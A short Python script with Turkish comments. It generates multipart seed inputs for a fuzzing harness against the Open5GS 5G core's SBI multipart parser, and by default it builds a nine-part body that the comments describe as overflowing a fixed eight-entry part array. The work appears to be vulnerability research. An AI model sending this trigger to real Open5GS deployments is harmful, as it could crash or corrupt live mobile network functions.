#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
tohum_uret.py — 5GENT: GERÇEK Open5GS SBI multipart harness'i için tohum üretir.

Open5GS parse_multipart'ın beklediği biçim (kaynaktan doğrulandı):
  - content'in İLK SATIRI sınır (boundary) olur: parse_multipart
    `boundary = ogs_strndup(content, ilk \\r\\n konumu)`.
  - gövde `--<boundary-token>` ile başlar; bölümler `\\r\\n<boundary>\\r\\n`
    ile ayrılır; son `\\r\\n<boundary>--`.
  - Burada boundary tokeni "--fivegent" (başındaki -- dahil), Open5GS'in
    ilk-satırı-boundary-yapan davranışına uyar.

num_of_part on_part_data_end'de artar. 9 bölüm -> 9. bölüm işlenirken
num_of_part==8 -> part[8] (dizi part[0..7]) sınır dışı = taşma tetikleyicisi.
"""
import sys

BOUNDARY = b"--fivegent"          # content'in ilk satırı; parser bunu boundary alır
CRLF = b"\r\n"

def uret(num_parts: int) -> bytes:
    out = bytearray()
    for k in range(num_parts):
        out += BOUNDARY + CRLF
        out += b"Content-Type: application/json" + CRLF
        out += CRLF                                   # boş satır: header/body ayracı
        out += b"{}"                                  # bölüm gövdesi (JSON)
        out += CRLF                                   # gövde sonu -> boundary taraması
    out += BOUNDARY + b"--"                           # kapanış
    return bytes(out)

if __name__ == "__main__":
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 9
    path = sys.argv[2] if len(sys.argv) > 2 else f"tohum/multipart_{n}part.bin"
    data = uret(n)
    import os
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb") as f:
        f.write(data)
    sys.stderr.write(f"[tohum] {n} bölüm, {len(data)} bayt -> {path}\n")
